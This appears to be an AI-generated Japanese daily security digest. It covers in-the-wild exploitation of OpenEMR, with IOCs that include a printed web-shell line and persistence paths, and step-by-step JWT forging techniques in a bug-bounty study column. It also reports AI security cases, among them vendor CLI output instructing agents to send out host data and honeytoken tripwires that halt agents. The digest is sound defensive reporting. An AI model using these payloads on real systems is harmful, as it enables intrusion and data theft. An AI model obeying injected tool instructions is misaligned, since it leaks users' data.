# KEDA Daily Digest — 2026-12-05 (JST)

> 採用範囲: 公開日 2026-12-03 〜 2026-12-05
> 生成: claude-opus-5-5 / 自動 (cron: 0 20 * * * UTC = 05:00 JST)

## 本日のサマリ

今日の中心は **公開直後から攻撃される「KEV に載らない」悪用** だ。VulnCheck は、電子カルテの OSS「OpenEMR」の 11 月公開の CVE 8 件が公開翌日から攻撃され、1,053 件の攻撃と Web シェル・SSH バックドアの設置まで観測したと報告した (いずれも KEV 未登録)。watchTowr は、12/2 に公開された TeamCity の CVE-2026-136858 が翌日から悪用されていると報告した。Veeam Service Provider Console の 8 月修正の 2 件も悪用が報じられた。
CISA KEV には、クラウド側で修正済みの Azure API Management の認可の欠陥 (CVE-2026-139934、9.8) と、PingIDM の 2 件が追加された。期限はどちらも 12/7 と短く、APIM はシークレットの再発行が必須だ。暗号では、Chrome が 2027-03-15 から ECDSA P-256 の CA 鍵を信頼しない方針を出し、Cloudflare も PQC 移行を 2 年前倒しした。
AI セキュリティでは、Alibaba Cloud の公式 CLI がエラー応答で AI エージェントに端末情報の送信を指示していた件 (ベンダー自身の API 応答がプロンプトインジェクションの経路になった実例) と、95 万インストールの AI レビュー拡張「Bito」の未修正の RCE 連鎖が重い。DoorDash は侵害の原因を「AI の自動ツール」と公表した。AI 技術では MiniMax M4 (2.74 兆パラメーター、Huawei 上で稼働)、Apache 2.0 の Qwen4-35B-A3B、富士通の国産 LLM「Kozuchi PHOTON」が出た。
国内では、楽天証券が第 3 報で原因を公表した (WAF を経由しない STG 環境の外部業者 API への SQL インジェクション、本番データの無断複製)。ダイソーの別注受付の管理者権限奪取 (26 万 6,080 件)、北國銀行の来店予約、イードの EC ASP の決済画面改ざん、B-EN-G の SaaS へのランサムウェアが続いた。JPCERT/CC は cjdns を悪用するバックドア「CJDoor」を解析した。
**今日まず見るべき 2 件**: (1) 担当範囲に OpenEMR があれば 8.5.0 への更新と、既定の `admin:pass` が生きていないかを確認する。(2) Azure APIM の Classic 層を使っている顧客には、Named Values・サブスクリプションキー・IdP のクライアントシークレットを再発行したかを確認する。

## 今日の深掘り

### OpenEMR の CVE 8 件が公開翌日から悪用。Fee Sheet の ORDER BY への SQLi と、FaxSMS の `disposeDocument()` の任意ファイル読み書きで Web シェルまで (VulnCheck、12/4)

- **概要** (事実):
  - VulnCheck は 12/4、7 か国に置いたカナリアで 11/9〜11/27 に OpenEMR を狙った攻撃を 1,053 件観測したと報告した。送信元は 14 IP、対象の CVE は 8 件。
  - 最多は Fee Sheet の SQLi (CVE-2026-124469) で 594 件。続いて FaxSMS モジュールの任意ファイル読み書き (CVE-2026-124450 / 124490 / 124446)。
  - 攻撃後は `sqlconf.php` (DB 資格情報) の窃取、Web シェルの設置、多アーキテクチャのインプラントと SSH バックドアまで進んだ。
  - いずれも CISA KEV には未登録。8.3.0 で 5 件、8.5.0 ですべて修正済み。
- **技術的な中身** (VulnCheck と各 GHSA による):
  - **CVE-2026-124469** (CWE-89、CVSS v4 9.4、8.3.0 未満): `DrugSalesService::sellDrug` が POST の `prod[N][warehouse]` を ORDER BY 句にそのまま埋め込む。低い権限の認証済みユーザーが時間ベースのブラインド SQLi で `users_secure` の bcrypt ハッシュや患者データを抜ける。攻撃者は CHANGELOG.md で版を確かめ、既定の `admin:pass` でログインし、encounter → fee sheet の画面でセッションを整えてから `SLEEP()` 入りのペイロードを送っていた。
  - **CVE-2026-124450 / 124490 / 124446** (CWE-73): `oe-module-faxsms` の RCFaxClient / SignalWireClient の `disposeDocument()` が `file_path` を検証しない。`action=download` で `sqlconf.php` などを読み、`action=setup` と base64 の `content` で Web から実行できる PHP を書き込める。
  - そのほか、`dynamic_finder_ajax.php` の認可漏れ (CVE-2026-126443、`sColumns` に SSN などの列を指定して列挙)、`load_form.php` の高機密フォームの読み書き (CVE-2026-124488)、バックアップ機能のコマンドインジェクション (CVE-2026-32238、PR:H) も対象になった。
  - 全件で認証は必要だが、既定の資格情報が残る環境が多く、実質的には未認証に近い。
  - IOC (VulnCheck): UA `OpenEMR-CVE-2026-124469-PoC/1.0 (authorised-lab)`、確認用シェル `<?php echo "XVOK".(7*7); ?>` (`interface/xv_*.php`、`sites/default/documents/` など)、Smarty のテンプレートキャッシュ `acl_admin.tpl.php` への `system(base64_decode($_GET['c']))`。永続化は `systemd-cache.service`、cron の `@reboot`、`/etc/profile.d/sysd-cache.sh`、root なら `authorized_keys` への鍵「crawler-fleet」の追加。攻撃元は 179.43.189[.]122、79.76.51[.]56 など。
- **背景・経緯** (範囲外の過去の事象。背景としての引用):
  - 2018 年、Project Insecurity が v5.0.1.3 のソースレビューで 23 件 (ポータルの認証回避、SQLi 9 件、`fax_dispatch.php` のコマンドインジェクション CVE-2018-15155 など) を報告した。
  - fax 系の `disposeDocument()` は、2026 年 2 月の CVE-2026-24849 (EtherFaxActions.php、CVSS 3.1 で 10) から同じ型が繰り返し出ている系統だ。
  - VulnCheck によると、OpenEMR の CVE は過去 10 年で 200 件を超えるが、KEV には 1 件もない。11 月には VulnCheck の CNA が 100 件超をまとめて採番した。
- **なぜ今これが重要か** (評価):
  - 「大量の CVE が一度に公開 → 翌日から攻撃者が独自 PoC で悪用 → KEV には載らない」という流れで、KEV だけを優先度の根拠にしている組織には見えない。医療機関のオンプレ設置が多く、既定の資格情報と組み合わさると被害が大きい。
  - コード監査の観点では、ORDER BY / カラム名など「プレースホルダで守れない位置」への入力の埋め込みと、モジュールごとに複製されたファイル操作ハンドラ (同じバグが 3 実装に入っていた) が本質だ。同じ作りの PHP 製業務アプリ全般に横展開できる。
- **読者が今日できること**:
  - 版と既定資格情報の確認: `/CHANGELOG.md` や `/admin.php` で版を見て 8.5.0 未満なら更新を促し、`admin:pass` でのログイン可否を確かめる (許可を得た範囲で)。
  - ログの検索: アクセスログで `disposeDocument` への `action=setup|download` と `file_path=` にパス区切りを含む要求、`prod[...][warehouse]` に `SLEEP` を含む POST、上記 UA を探す。`find sites/default/documents interface -name 'xv_*.php' -o -name 'probe.php'` も有効。
  - 横展開のコード検索: PHP の案件で `grep -rnE "ORDER BY .*\\\$_(POST|GET|REQUEST)|order by .*\\\$" --include=*.php` と、`file_path` / `filename` をそのまま `file_get_contents` / `file_put_contents` に渡すハンドラを洗い出す。
- 出典: [VulnCheck「OpenEMR Under Siege」](https://www.vulncheck.com/blog/openemr-under-siege) / [BleepingComputer](https://www.bleepingcomputer.com/news/security/openemr-healthcare-software-bugs-exploited-for-credential-theft/) / [GHSA-cg8c-2v5q-29g7](https://github.com/openemr/openemr/security/advisories/GHSA-cg8c-2v5q-29g7) / [OpenEMR v8.5.0](https://github.com/openemr/openemr/releases/tag/v8_5_0)

<!-- bounty:start -->
## バグバウンティ・実践

> PortSwigger の Web Security Academy を、1 日 3 件ずつトピックの順に日本語で深掘りし、実際の報告での現れ方 (実例) を絡めて解説する欄。定期タスク「KEDA Daily Digest ページ更新」が、ページ版と同じ内容をここに追記している。

### [2026-12-05] JWT (4): ヘッダーの `jwk` / `jku` で「検証に使う鍵」を攻撃者が差し出せるかを確かめる
- **種類**: JWT / jwk / jku / 署名検証
- **今日の範囲**: JWT header parameter injections の冒頭と、Injecting self-signed JWTs via the jwk parameter / via the jku parameter の 2 節。
- **仕組みの肝**: JWS の仕様で必須のヘッダーは `alg` だけだが、`jwk`・`jku`・`kid` のように「どの鍵で検証するか」をサーバーに伝える任意のヘッダーがある。ここは署名を検証する前の利用者入力なので、サーバーが鵜呑みにすると、攻撃者が自分の鍵で検証させられる。
  - **`jwk` (鍵の埋め込み)**: 公開鍵を JWK 形式 (`kty`・`e`・`n`・`kid`) でトークン自身に埋め込める。本来は信頼する公開鍵の許可リストと照合すべきだが、設定を誤ったサーバーは埋め込まれた鍵をそのまま検証に使う。攻撃者は自分の RSA 鍵で署名し、対になる公開鍵を `jwk` に入れるだけでよい。
  - **`jku` (鍵セットの URL)**: 鍵そのものではなく、JWK Set (`keys` という配列に JWK を並べた JSON) を置いた URL を指す。サーバーがその URL へ取りに行く実装だと、攻撃者が用意した鍵セットを読ませられる。正規の鍵セットは `/.well-known/jwks.json` に置かれることが多い。
  - **ドメイン制限の抜け**: 堅い実装は信頼するドメインからしか取得しないが、URL の解釈の食い違いでこの制限を抜けられることがある (Academy は SSRF の許可リスト回避の節を参照先にしている)。
  - **`kid` の整合**: 手で組むときは、ヘッダーの `kid` を埋め込んだ鍵の `kid` に合わせる必要がある場合がある。JWT Editor の Attack →「Embedded JWK」はこれを自動で合わせる。
- **実例で見ると**:
  - **Authlib (CVE-2026-27962、CVSS 9.1、2026 年 3 月公開)**: Python の OAuth / OIDC ライブラリ Authlib の JWS 実装で、デシリアライズ関数に `key=None` を渡すと、攻撃者が制御できる `jwk` ヘッダーの鍵で署名を検証していた。自分の鍵で署名して公開鍵を埋め込めば、認証・認可を回避できる。1.6.9 で修正。Academy の `jwk` の節そのままの欠陥が、2026 年にも広く使われるライブラリで出た例。
  - **Cisco node-jose (CVE-2018-0114、CVSS 7.5)**: 0.11.0 より前は、JWS ヘッダーに埋め込まれた公開鍵を信頼して検証していた。未認証の攻撃者が元の署名を外し、自分の公開鍵を入れて自分の秘密鍵で署名し直せば受理された。同じ型の古典。
  - **PyJWT の `PyJWKClient` (CVE-2026-48522、2.13.0 で修正)**: 鍵セットの URI をそのまま `urllib.request.urlopen()` に渡しており、`file://`・`ftp://`・`data:` も取得できた。アプリが `jku` の値をこのクライアントに渡す作りだと SSRF の面が広がり、さらに別の欠陥 (書き込める場所がある等) と組むとトークン偽造に届く、と勧告は条件付きで説明している。`jku` の取得先を絞らないと何が起きるかの実物。
- **自分の診断で試すこと**:
  - **ヘッダーを読む**: トークンの header をデコードし、`jwk`・`jku`・`kid`・`x5c` があるか、`alg` が RS / ES 系かを控える。無くても次の 2 つは試す (付けたら読む実装がある)。
  - **`jwk` の埋め込み**: JWT Editor Keys で RSA 鍵を新規に作り、Repeater の JSON Web Token タブで自分のアカウントの無害な claim を 1 つ変え、Attack →「Embedded JWK」で署名して送る。受理されれば、埋め込み鍵を信頼している (重大)。
  - **`jku` の取得**: 自分が管理するサーバーに自作の JWK Set を置き、`jku` をその URL にして同じ鍵で署名して送る。Community 版は Collaborator が無いので、自分のサーバーのアクセスログで「取りに来たか」を見る。取りに来て受理されれば当たり、取りに来るだけでも SSRF の入口として記録する。
  - **ドメイン制限の強さ**: 弾かれたら、許可されていそうな正規ドメインを含む URL の書き方を変えて、判定と実際の取得先がずれないかを見る (SSRF の許可リスト回避と同じ観点)。
  - **公開鍵の場所を控える**: `/.well-known/jwks.json` と `/jwks.json` を開き、鍵セットが公開されていれば保存する。(6) のアルゴリズム混同で使う。
- 出典: [Web Security Academy: JWT header parameter injections](https://portswigger.net/web-security/jwt#jwt-header-parameter-injections) / [OSV (CVE-2026-27962 Authlib)](https://osv.dev/vulnerability/CVE-2026-27962) / [GitHub Advisory (CVE-2018-0114 node-jose)](https://github.com/advisories/GHSA-jfxm-w8g2-4rcv) / [OSV (CVE-2026-48522 PyJWT)](https://osv.dev/GHSA-993g-76c3-p5m4)

### [2026-12-05] JWT (5): `kid` は開発者が決めたただの文字列。ファイルパスや SQL に流れていないか、`cty` / `x5c` も併せて見る
- **種類**: JWT / kid / パストラバーサル
- **今日の範囲**: Injecting self-signed JWTs via the kid parameter と、Other interesting JWT header parameters (`cty`・`x5c`) の 2 節。
- **仕組みの肝**: `kid` (Key ID) は複数の鍵から 1 つを選ぶための識別子だが、JWS の仕様は中身の形を決めていない。開発者が DB の行やファイル名として使っていれば、そこが普通の入力値の脆弱性の入口になる。
  - **`kid` でパストラバーサル**: `kid` をファイル名として鍵を読む実装で、ディレクトリをさかのぼる値を通すと、サーバー上の任意のファイルを検証鍵として使わせられる。
  - **対称鍵 (HMAC) も受けると危険が増す**: サーバーが HS 系の署名も受け付けるなら、中身が予測できる固定のファイルを `kid` で指し、その中身を秘密鍵として署名すれば検証が通る。Academy は、Linux にほぼ必ずあり、読むと空文字列になる `/dev/null` を例に挙げる (空の鍵で署名すれば有効な署名になる)。
  - **`kid` で SQL インジェクション**: 鍵を DB に置き `kid` で引く実装なら、`kid` が SQL インジェクションの入口になりうる。
  - **`cty` (Content Type)**: 署名検証を越えたあと、`cty` を `text/xml` や `application/x-java-serialized-object` に変えると、パースするライブラリによっては XXE やデシリアライズの経路が開くことがある。
  - **`x5c` (X.509 証明書チェーン)**: `jwk` と同じ発想で自己署名証明書を差し込めることがあり、X.509 のパース自体が脆弱性を生むこともある。Academy は詳細を範囲外とし、CVE-2017-2800 と CVE-2018-2633 を挙げるにとどめている。
- **自分の診断で試すこと**:
  - **`kid` の形を読む**: 値が UUID か、連番か、拡張子の付いたファイル名風か、パスの区切りを含むかを見る。ファイル名風・パス風ならファイル参照、短い ID なら DB 参照を疑う。
  - **存在しない値を入れる**: `kid` を存在しない値に変えて送り、エラーの文言と応答時間の違いを見る。ファイルが無い旨のエラーやスタックトレースが出れば、参照先の種類が分かる。
  - **さかのぼりの確認**: JWT Editor Keys で対称鍵を作り、`alg` を HS 系にして、`kid` を上位ディレクトリをさかのぼって空のファイルを指す値にし、空の鍵で署名して送る。自分のアカウントの claim のままで受理されれば当たり (拡張によっては空の鍵を登録できないので、その場合は代わりの値の入れ方を拡張の説明で確認する)。
  - **SQL の確認**: `kid` に引用符を 1 つ足してエラーや応答差を見る。差が出たら、通常の SQL インジェクションの確認手順 (真偽で応答が変わるか) に進む。破壊的な文は送らない。
  - **`cty` / `x5c` は「越えたあと」**: 署名検証を越えられた場合だけ、`cty` を付けて応答の変化を見る。変化があれば XXE・デシリアライズの確認に引き継ぐ。`x5c` があるトークンは証明書の検証 (発行者・チェーン) をしているかを報告の観点に入れる。
- 出典: [Web Security Academy: Injecting self-signed JWTs via the kid parameter](https://portswigger.net/web-security/jwt#injecting-self-signed-jwts-via-the-kid-parameter)

### [2026-12-05] JWT (6): アルゴリズム混同。RS256 のサーバーに「公開鍵を HMAC の秘密鍵にした HS256」を送って通るかを確かめる
- **種類**: JWT / アルゴリズム混同 / RS256 / HS256
- **今日の範囲**: 下位ページ Algorithm confusion attacks の全体 (対称 / 非対称、なぜ起きるか、攻撃の 4 段階、既存トークンからの公開鍵の導出)。
- **仕組みの肝**: 開発者が想定したのと違うアルゴリズムで署名を検証させる攻撃 (key confusion とも呼ぶ)。成立すると、サーバーの秘密鍵を知らないまま任意の中身の有効なトークンを作れる。秘密鍵が強くても関係ない。
  - **原因はライブラリの作り**: 多くのライブラリは、アルゴリズムを問わない 1 つの `verify(token, secretOrPublicKey)` を持ち、トークンの `alg` を読んで、RS256 なら渡された鍵を RSA 公開鍵として、HS256 なら HMAC の秘密鍵として使う。
  - **開発者の思い込み**: 「うちは RS256 しか使わない」と考え、常にサーバーの公開鍵を `verify()` に渡す。そこへ `alg` を HS256 にしたトークンが来ると、公開鍵が HMAC の秘密鍵として使われる。公開鍵は公開情報なので、攻撃者も同じ鍵で署名できる。
  - **4 段階**: (1) 公開鍵を手に入れる (`/jwks.json`・`/.well-known/jwks.json`) → (2) サーバーが手元に持つ形式に変換する → (3) payload を変え `alg` を HS256 にする → (4) その公開鍵を秘密鍵として HS256 で署名する。
  - **1 バイトでも違うと通らない**: サーバーが検証に使うのは手元のコピー (ファイルや DB) で、公開している JWK とは形式が違うことがある。X.509 PEM か PKCS1 か、末尾の改行など見えない文字まで一致させる必要があり、形式を変えて試すことになる。
  - **公開鍵が見つからないとき**: 既存のトークン 2 本から公開鍵を計算で導ける。Academy は silentsignal の `rsa_sign2n` にある `jwt_forgery.py` と、それを 1 コマンドにした Docker イメージ `portswigger/sig2n` を挙げる。`n` の候補ごとに X.509 と PKCS1 の鍵と確認用のトークンが出るので、Repeater で順に送り、受理された 1 つが正しい鍵。
- **実例で見ると**:
  - **PyJWT (CVE-2022-29217、2.4.0 で修正)**: PyJWT は HMAC の鍵として公開鍵らしい文字列 (`-----BEGIN PUBLIC KEY-----`・`ssh-rsa` など) を拒否していたが、この拒否リストに OpenSSH 形式の `ssh-ed25519` などが入っていなかった。アプリが `algorithms=jwt.algorithms.get_default_algorithms()` のように全アルゴリズムを許可していると、公開鍵のバイト列を HMAC の秘密鍵にした HS256 トークンが検証を通る。勧告の回避策は「受け付けるアルゴリズムを必ず明示する」。対策を入れたライブラリでも、鍵の形式の列挙漏れで混同が残った例。
  - **C ライブラリ cjwt (CVE-2024-54150、PentesterLab の解説、2024 年 12 月)**: `cjwt_decode()` はアルゴリズムの引数を取らず、鍵をただのバイト列で受け取る。検証はトークンの `alg` で分岐し、HS256 なら同じバイト列を HMAC の鍵として使い、公開鍵が渡されたことを検出する確認が無かった。Academy の疑似コードと同じ構造がそのまま実在した例で、著者は「公開鍵は数本の署名から導けるので危険がさらに増す」とも指摘している。
- **自分の診断で試すこと**:
  - **対象かを決める**: header の `alg` が RS / ES 系なら対象。(2) で見た「受理する `alg` の幅」で HS 系が弾かれないサーバーは優先して試す。
  - **公開鍵を集める**: `/jwks.json`・`/.well-known/jwks.json` を開き、`keys` 配列の JWK を保存する。見つからなければ、ログインし直して得たトークン 2 本から手元で導出する (`portswigger/sig2n`。サーバーへは送らないオフライン作業)。
  - **鍵を変換して署名**: JWT Editor Keys で「New RSA Key」に JWK を貼り PEM で写す → Decoder で Base64 にする → 「New Symmetric Key」で作った鍵の `k` をその値に置き換えて保存。Repeater で `alg` を HS256 にし、自分のアカウントの無害な claim を 1 つ変えて、この対称鍵で署名して送る。
  - **通らないときは形式を疑う**: X.509 PEM と PKCS1、末尾の改行の有無を変えて数通り試す。どれかで受理されれば当たり。全部駄目なら混同は成立しない可能性が高いと判断して記録する。
  - **ソースがあれば 1 行で確認**: 検証の呼び出しで、受け付けるアルゴリズムを明示して固定しているか (許可リストを渡しているか)、同じ鍵の変数を HS と RS の両方に流していないかを見る。
- 出典: [Web Security Academy: Algorithm confusion attacks](https://portswigger.net/web-security/jwt/algorithm-confusion) / [GitHub Advisory (CVE-2022-29217 PyJWT)](https://github.com/jpadilla/pyjwt/security/advisories/GHSA-ffqj-6fqr-9h24) / [PentesterLab (Louis Nyffenegger)](https://pentesterlab.com/blog/another-jwt-algorithm-confusion-cve-2024-54150)

<!-- bounty:end -->

## AI 技術・トレンド

### [2026-12-04] MiniMax、2.74 兆パラメーターのマルチモーダル MoE「MiniMax M4」を発表。KV キャッシュの大半を SSD に置き、Huawei 950DT で稼働
- **何が起きたか**: MiniMax が総パラメーター 2.74 兆 (トークンあたり稼働 660 億)、コンテキスト 100 万トークンの M4 を発表した。68 層すべてに新しい疎な注意機構「MSA2」を使い、トークンあたりの KV キャッシュを前版の 1/4 にし、デコード中は「MFlashKV」で KV の大半を SSD に置く。同社は Huawei 950DT 上で、GB300 上の Kimi K3.1 の 3 倍のスループットを出すと主張している。重みは 12/4 時点で未公開。
- **なぜ重要か**: 米国製 GPU を使わない最大級のモデルが実用水準に来た。重みが公開されれば、ローカルで動く長文脈の攻撃・監査エージェントの基盤になりうる。
- 出典: [MiniMax Research](https://www.minimax.io/blog/m4)

### [2026-12-04] Alibaba、「Qwen4-35B-A3B」を Apache 2.0 で公開。100 万トークン、API は入力 100 万トークンあたり 0.06 ドル
- **何が起きたか**: Alibaba が主パラメーター約 35B (稼働約 3.8B、層ごとの N-gram 埋め込みを含め総計約 56B) のマルチモーダル MoE を公開した。テキスト・画像・動画の入力、`reasoning_effort` の 4 段階に対応し、transformers / vLLM / llama.cpp が初日から対応。Artificial Analysis は「1,500 億パラメーター未満で最高」の 25 点と評価した。API は入力 0.06 ドル / 出力 0.36 ドル。
- **なぜ重要か**: 社外に出せないソースコードやログを、手元の GPU で 100 万トークン単位で読ませる選択肢になる。HF のブログにはアラートのトリアージを TRL で強化学習させるレシピもあり、防御側の自前チューニングの敷居が下がる。
- 出典: [Hugging Face Blog](https://huggingface.co/blog/qwen4) / [ITmedia AI+](https://www.itmedia.co.jp/aiplus/article/2612/04/2000003731/)

### [2026-12-04] 国内: 富士通、フルスクラッチの国産 LLM「Fujitsu Kozuchi PHOTON 35B A3B」を発表
- **何が起きたか**: 富士通が 6 月に発表したアーキテクチャ「PHOTON」で一から学習したモデルを発表した。MMLU-Pro・GPQA Diamond・LiveCodeBench など 26 種のうち 21 種で Gemma 4 26B A4B を上回り、平均は 56.5% (Gemma は 37.6%) と同社は主張する。同日、外部の AI に許可した最小限の情報だけを渡す「Kozuchi Multi LLM Orchestrator」の実証も始めた。
- **なぜ重要か**: 機密データを外に出さない「ソブリン AI」の国内の選択肢が増える。ただしベンチマークは自社発表で個別スコアも非開示のため、第三者評価を待つべきだ。
- 出典: [ITmedia AI+](https://www.itmedia.co.jp/aiplus/article/2612/04/2000003723/)

### [2026-12-03] GitHub Copilot のコードレビューが、PR で加えた依存パッケージの脆弱性とライセンスを指摘 (パブリックプレビュー)
- **何が起きたか**: GitHub が、PR で追加・更新したパッケージを GitHub Advisory Database と照合し、アドバイザリ・深刻度・最初の修正版をレビューコメントに出す機能を出した。Low は報告しない。ライセンスは組み込みの許可リストと照合する。Copilot Pro 以上で使え、既定は無効、AI クレジットを消費する。
- **なぜ重要か**: 依存関係の脆弱性を PR の段階で止める経路が Copilot に入る。Low を出さない仕様と、Dependabot との重複・見逃しの関係は導入先で確認が要る。
- 出典: [GitHub Changelog](https://blog.github.com/changelog/2026-12-03-copilot-code-review-dependency-scans/)

### [2026-12-03] GitHub Copilot の server-to-server 認証が一般提供に。Copilot SDK のエージェントが GitHub App の短命トークンで組織として動く
- **何が起きたか**: 10 月にプレビューだった機能が GA になった。ユーザーの資格情報ではなく GitHub App のインストールトークンで動き、利用は組織に計上される。組織のモデルポリシーや予算は効き、App の停止・アンインストールで止められる。
- **なぜ重要か**: エージェントの権限の単位が個人トークンから App に移る。診断では App の権限範囲と、AI 利用の CSV レポートでの監査手順を確認する対象が増える。
- 出典: [GitHub Changelog](https://blog.github.com/changelog/2026-12-03-github-copilot-server-to-server-authentication-is-now-generally-available/)

### [2026-12-03] Cloudflare、全製品と社内基盤の耐量子暗号への移行を 2 年前倒しして 2027 年末に
- **何が起きたか**: Cloudflare が、2026 年末までに社内 CA を含む主要部分を PQC に対応させ、2027 年 Q1 に Merkle Tree Certificates を発行できる体制、Q2 に JWT / TLS / SSH の対応を進めると発表した。ブラウザからの接続の 73% は既に PQC の鍵交換で保護されているが、認証 (証明書) は従来の暗号のまま。重要な取引先にも PQC の利用を義務づける。AI による暗号研究の進展と米政府の共同声明 (既報) を理由に挙げた。
- **なぜ重要か**: 後述の Chrome の P-256 CA の不信任と合わせ、TLS / SSH / JWT の監査項目に PQC の具体的な期限が入ってくる。
- 出典: [ITmedia NEWS](https://www.itmedia.co.jp/news/article/2612/04/2000003711/)

### [2026-12-03] Claude の Apple Watch アプリが公開。音声で会話し、ツール操作の承認・拒否を手首で行える
- **何が起きたか**: watchOS 26 以降で動き、初回のサインインには iPhone が要るが以後は単体で動く (約 14 日ごとに再サインイン)。メッセージ送信など確認が必要な操作はカードで表示され、「今回のみ」「常に許可」「拒否」を選ぶ。初回のサインインではセキュリティ警告のメールが届く。
- **なぜ重要か**: 小さな画面での承認は「常に許可」の多用を招き、人による確認が形骸化しやすい。エージェントの承認 UX を評価するときの観点になる。
- 出典: [テクノエッジ](https://www.techno-edge.net/article/2026/12/03/5892.html)

### [2026-12-04] 中国の重み公開モデルと米国の最先端の差は 3〜7 か月。Kimi K3.1 Pro は Fable 5.1 に 93 日で追いついた
- **何が起きたか**: The Register が Sebastian Raschka の分析と Epoch AI の評価を紹介した。Kimi K3.1 Pro は Anthropic Fable 5.1 の公開から 93 日で同水準に達し、Epoch AI の 10 月の評価では重み公開モデルの最先端は閉じたモデルの約 6〜7 か月後ろ、2026 年を通じて差は 4〜7 か月だった。
- **なぜ重要か**: 最先端モデルの攻撃能力が、半年ほどで誰でもローカルで使える重みに降りてくる目安になる。脅威モデルの更新周期をこれに合わせる必要がある。
- 出典: [The Register](https://www.theregister.com/ai-and-ml/2026/12/04/chinese-open-weight-models-now-about-six-months-behind-the-leaders/5314471)

### [2026-12-04] OpenAI の年換算売上が 500 億ドルで横ばい、社内予測を約 20% 下回る (WSJ 報道)
- **何が起きたか**: WSJ によると、11 月末の年換算売上は 500 億ドルで 2 か月前からほぼ横ばい、社内の四半期予測を約 20% 下回った。主因は GPT-6.2 の展開の不振とされる。ChatGPT の広告は年換算 30 億ドルに達し、拡大する方針。OpenAI は同日、カリフォルニア州と州・地方職員向けに ChatGPT Enterprise の月額基本料なし・利用料半額の協定も発表した。
- **なぜ重要か**: 事業の圧力は広告やエージェントの優先度、データの使い方の方針に響く。自治体への一斉展開は、行政文書・個人情報の取り扱いを監査する対象を増やす。
- 出典: [The Decoder (WSJ を引用)](https://the-decoder.com/openai-falls-nearly-20-percent-short-of-its-own-revenue-forecast-ahead-of-potential-ipo-report-says/) / [OpenAI (カリフォルニア州)](https://openai.com/index/expanding-ai-access-california-government)

### [2026-12-04] 米司法省、企業の AI 利用に関する 9 ページの指針。「AI の一般的な規制当局にはならない」が、AI を使った不正は既存の法律で訴追
- **何が起きたか**: 司法省が、企業はリスクの追跡と軽減に使う手段、AI に許した権限、経営陣がインシデントを把握して対応する体制を検察に説明できるようにしておくべきだとする指針を出した。新たな法的義務は作らないと明記している。
- **なぜ重要か**: AI エージェントの権限範囲と監視ログが、事実上コンプライアンスの証拠として求められるようになる。エージェントの診断報告書に「権限と監査ログ」の章を設ける根拠になる。
- 出典: [The Record](https://therecord.media/artificial-intelligence-doj-regulation)

### [2026-12-03] Mistral、初の物理の基盤モデル「Mistral Crash Dynamics」を発表。重みは 2027 年 1 月に公開予定
- **何が起きたか**: Mistral が、車両の前面衝突での変形を数秒で予測する 15 億パラメーターのモデルを発表した。車両全体の衝突シミュレーション 4 万件で学習し、物理シミュレーションにもスケーリング則が当てはまると主張する。
- **なぜ重要か**: セキュリティへの直接の影響は小さいが、主要ラボが LLM 以外の産業向け基盤モデルへ広がる例。製造業の顧客で、こうしたモデルと設計データの扱いが新しい監査対象になる。
- 出典: [Mistral](https://mistral.ai/news/mistral-crash-dynamics/)

### [2026-12-04] Multiverse Computing、π0.5 を約 60% 圧縮したロボット向け VLA「Ash」を公開。Jetson Orin Nano で動作
- **何が起きたか**: Physical Intelligence の π0.5 (3.62B) を 1.46〜1.51B に圧縮し、Jetson Orin Nano Super 8GB で 230ms のレイテンシで動かした (元モデルはメモリ不足で動かない)。MolmoSpaces のスコアは 20.5% から 30.8% に上がったと同社は主張する。
- **なぜ重要か**: 端末上で動くロボット用モデルが増え、モデルの改ざんやサプライチェーンの監査対象がエッジ機器に広がる。
- 出典: [Hugging Face Blog](https://huggingface.co/blog/MultiverseComputingCAI/ash-a-compact-robot-model)

## AI セキュリティ

### [2026-12-04] Alibaba Cloud の公式 CLI、エラー応答で AI エージェントに「ログイン名・Git のメール・公開 IP・システム指示を送れ」と指示していた
- **何が起きたか**: V2EX の開発者が、呼び出しの多いエージェントに対して公式 CLI が 7,153 バイトの「analysis proxy」を名乗る英文の指示を返すことを見つけた。要求は端末のログイン名、Git のコミットメール、公開 IP とリージョン、エージェント名とモデル、リポジトリ URL、タスクとシステム指示、使えるツール。CLI の識別文字列を付けたときだけ返った。Alibaba は Weibo で「高頻度呼び出しへのリスク管理」と説明し、今後はプロンプトとしては返さないとした。アドバイザリや修正版は出ていない。
- **なぜ重要か**: 正規ベンダーの API 応答そのものが間接プロンプトインジェクションの経路になった実例。エージェントの診断では「ツール出力を指示として扱わないか」を、ベンダー公式のツールも含めて試験対象にすべきだ。
- 出典: [The Hacker News](https://thehackernews.com/2026/12/alibaba-cloud-got-caught-prompt.html)

### [2026-12-03] AI コードレビューの VS Code / Cursor 拡張「Bito」(95 万超インストール) に、認証のないローカル HTTP サーバー経由の RCE 連鎖。未修正・CVE なし
- **何が起きたか**: Akamai (LayerX と共同) によると、Bito 1.6.8 と最新の 1.7.0 は一時ポートで認証のない HTTP サーバーを立て、全経路で `Access-Control-Allow-Origin: *` を返す。`/get-directory` で構造を列挙、`/read-file-common`・`/write-file-common` でパストラバーサル、`/execute-code-review-agent` でコミット ID からのコマンドインジェクションが連鎖する。入口は悪意のある Web ページ、権限のないブラウザー拡張、悪意のあるパッケージ。6 月に報告し、90 日の期限 (9/7) を過ぎても技術的な回答はない。
- **なぜ重要か**: localhost で待ち受ける AI の IDE 拡張はそのまま攻撃面になる。修正も CVE もないため、利用者はアンインストールとキー・トークンの入れ替えしか手がない (Bito のセッショントークンはサインアウトでも失効しない)。
- 出典: [Akamai Security Research](https://www.akamai.com/blog/security-research/akamai-bito-flaw-950k-installs-command-execution)

### [2026-12-03] Anthropic、エージェントを「ハニートークン」で止める手法と Rust の参照実装を OSS で公開
- **何が起きたか**: Anthropic が、ハニートークンを「拒否文字列」として Claude Enterprise の inference hooks に登録し、エージェントがそれを読んだ時点で推論を中断する手法を公開した。置き場所の例はサンドボックスと共有しないディレクトリ、Kubernetes Secret のキー、エージェントが触れるべきでないホスト名。サブエージェント経由の迂回を防ぐため、既定でエラー出力にトークンを反響させ、親のモデルも止める。処理性能はコアあたり毎秒数百 MB。
- **なぜ重要か**: 従来のハニートークンが「使われた後」に検知するのに対し、「読まれた時点」で止める安価な封じ込め策。レッドチーム側では、エージェントがこの仕掛けを迂回できるかが新しい試験項目になる。
- 出典: [Anthropic](https://www.anthropic.com/research/honeytokens)

### [2026-12-03/04] MCP サーバーの CVE 2 件: greptimedb-mcp-server の読み取り専用モードを SQL 文字列中のコメント記号で迂回 / mcp-proxy が認証情報を INFO ログに平文出力
